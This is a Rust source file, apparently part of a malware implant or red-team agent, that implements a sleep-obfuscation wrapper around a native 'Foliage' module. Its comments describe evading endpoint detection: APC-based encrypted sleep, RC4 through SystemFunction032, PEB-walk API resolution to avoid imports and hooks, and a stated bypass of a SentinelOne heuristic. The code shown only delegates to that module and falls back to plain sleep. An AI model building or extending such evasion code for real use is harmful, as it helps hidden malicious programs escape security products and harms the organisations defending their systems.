//! Sleep Obfuscation Module
//!
//! Originally implemented Ekko (timer-queue based).
//! Now delegates to Foliage (Module 4) which uses APC-based sleep
//! with RC4 encryption via SystemFunction032 and PEB-resolved APIs.
//!
//! Foliage advantages over Ekko:
//!   - No timer queue (bypasses SentinelOne heuristic)
//!   - RC4 via SystemFunction032 (no custom cipher code)
//!   - APIs resolved via PEB walk (no imports)
//!   - NtProtectVirtualMemory via direct resolution (no hooks)
//!   - Per-sleep random key from RDTSC (never reused)

use log::{info, debug};

/// Configuration for sleep obfuscation
#[derive(Debug, Clone)]
pub struct SleepObfuscatorConfig {
    /// Sleep duration in milliseconds
    pub sleep_ms: u32,
    /// Whether to use encrypted sleep (always true with Foliage)
    pub use_ekko: bool,
}

impl Default for SleepObfuscatorConfig {
    fn default() -> Self {
        SleepObfuscatorConfig {
            sleep_ms: 5000,
            use_ekko: true,
        }
    }
}

/// Sleep Obfuscator — delegates to native Foliage module
pub struct SleepObfuscator {
    config: SleepObfuscatorConfig,
    initialized: bool,
}

impl Default for SleepObfuscator {
    fn default() -> Self { Self::new() }
}

impl SleepObfuscator {
    /// Create a new sleep obfuscator
    pub fn new() -> Self {
        SleepObfuscator {
            config: SleepObfuscatorConfig::default(),
            initialized: false,
        }
    }

    /// Create with custom config
    pub fn with_config(config: SleepObfuscatorConfig) -> Self {
        SleepObfuscator {
            config,
            initialized: false,
        }
    }

    /// Initialize — delegates to native foliage_init()
    pub fn init(&mut self) -> Result<(), String> {
        if self.initialized { return Ok(()); }

        if crate::native::foliage::init() {
            self.initialized = true;
            info!("[SleepObfusc] Foliage sleep initialized (RC4 + PEB resolve)");
            Ok(())
        } else {
            // Foliage failed — sleep will fall back to standard
            info!("[SleepObfusc] Foliage unavailable, using standard sleep");
            self.initialized = true;
            Ok(())
        }
    }

    /// Perform obfuscated sleep
    pub fn obfuscated_sleep(&self, duration_ms: u32) {
        debug!("[SleepObfusc] Sleeping {}ms (Foliage active: {})",
            duration_ms, crate::native::foliage::is_active());

        if crate::native::foliage::is_active() {
            crate::native::foliage::sleep(duration_ms);
        } else {
            // Fallback to standard sleep
            std::thread::sleep(std::time::Duration::from_millis(duration_ms as u64));
        }
    }
}

/// Quick init function
pub fn init() -> bool {
    let mut obf = SleepObfuscator::new();
    obf.init().is_ok()
}

/// Quick sleep function (backward-compatible with old ekko_sleep)
pub fn ekko_sleep(duration_ms: u32) {
    if crate::native::foliage::is_active() {
        crate::native::foliage::sleep(duration_ms);
    } else {
        std::thread::sleep(std::time::Duration::from_millis(duration_ms as u64));
    }
}
